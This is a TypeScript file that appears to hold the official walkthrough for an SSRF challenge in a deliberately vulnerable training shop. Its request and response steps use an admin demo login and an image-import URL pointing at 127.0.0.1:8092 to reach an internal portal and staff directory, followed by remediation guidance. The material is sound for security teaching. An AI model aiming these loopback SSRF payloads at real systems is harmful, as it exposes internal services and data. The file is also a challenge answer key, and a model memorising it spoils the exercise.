import type {Solution} from './ChallengeSolutions.js';

// The single displayed API07 walkthrough: localhost-only internal portal and /staff.
export const api07Walkthrough:Solution={
  "prerequisites": [
    "Isolated training lab with the internal portal bound to container loopback",
    "Shop Admin JWT, image-import feature, and Burp Repeater",
    "Reset Lab Data only if prior actions have modified the catalog"
  ],
  "steps": [
    {
      "title": "Step 1. Authenticate as administrator and locate image import",
      "explanation": "Sign in as Shop Admin and open the product image-import feature for product 1000. Observe the HTTP POST used to fetch an external image URL; the request must contain the administrator JWT.",
      "request": "POST /api/v1/auth/login HTTP/1.1\nContent-Type: application/json\n\n{\"email\":\"admin@tech-store.com\",\"password\":\"AdminDemo!2026\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"access_token\":\"<ADMIN_TOKEN>\",\"token_type\":\"Bearer\",\"expires_in\":3600}",
      "expected": "HTTP 200 and a JWT for Shop Admin. The example response omits the user object; use the token returned by the API in Burp Repeater."
    },
    {
      "title": "Step 2. Request the internal portal through the importer",
      "explanation": "Modify the URL field of the image-import POST to the container’s loopback HTTP service. Do not attempt to access resources outside the isolated lab.",
      "request": "POST /api/v1/products/1000/image/import HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>\nContent-Type: application/json\n\n{\"url\":\"http://127.0.0.1:8092/\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"status\":200,\"upstream_status\":200,\"preview\":\"<!doctype html>...Super Insecure Tech Store Internal Portal...<a href=\\\"/staff\\\">Staff directory</a>...\",\"image_saved\":false}",
      "expected": "HTTP 200. The preview reveals the internal portal homepage and a link to /staff. The example shows only part of the returned HTML; no image is saved."
    },
    {
      "title": "Step 3. Retrieve the internal staff directory",
      "explanation": "Use the /staff path discovered in the previous response with the same import endpoint and administrator token.",
      "request": "POST /api/v1/products/1000/image/import HTTP/1.1\nAuthorization: Bearer <ADMIN_TOKEN>\nContent-Type: application/json\n\n{\"url\":\"http://127.0.0.1:8092/staff\"}",
      "response": "HTTP/1.1 200 OK\nContent-Type: application/json\n\n{\"status\":200,\"upstream_status\":200,\"preview\":\"{\\\"organization\\\":\\\"Super Insecure Tech Store\\\",\\\"department\\\":\\\"Internal Operations\\\",\\\"employees\\\":[{\\\"name\\\":\\\"Emily Carter\\\",\\\"email\\\":\\\"emily.carter@tech-store.com\\\"},...] }\",\"image_saved\":false}",
      "expected": "The preview contains a JSON staff directory with four fictional employees, not an image. The example excerpt shows one employee; the actual preview also contains IDs, departments and additional employees."
    },
    {
      "title": "Step 4. Confirm server-side access to an internal resource",
      "explanation": "Compare the requested internal URL with the host-visible ports. The target listens on container loopback port 8092 and is not exposed as a direct public route; the backend fetches it on behalf of the browser.",
      "request": "GET /staff HTTP/1.1\nHost: 10.10.10.10:8090",
      "response": "HTTP/1.1 200 OK\nContent-Type: text/html\n\n<!doctype html>...Super Insecure Tech Store...",
      "expected": "Direct GET /staff on the public storefront is handled by the React SPA, not by the internal staff-directory service. By contrast, the image importer returned the internal JSON. This confirms the SSRF vulnerability."
    }
  ],
  "rootCause": "The image importer fetches arbitrary caller-supplied HTTP/HTTPS URLs without excluding loopback/private network destinations, then returns the fetched non-image content in its preview.",
  "remediation": "Allowlist approved image origins, block loopback/private/link-local destinations, revalidate DNS and redirect targets, and apply outbound network egress controls.",
  "afterFix": "POST /api/v1/products/1000/image/import with either http://127.0.0.1:8092/ or http://127.0.0.1:8092/staff must reject the destination. The preview must not contain internal HTML or employee JSON."
};
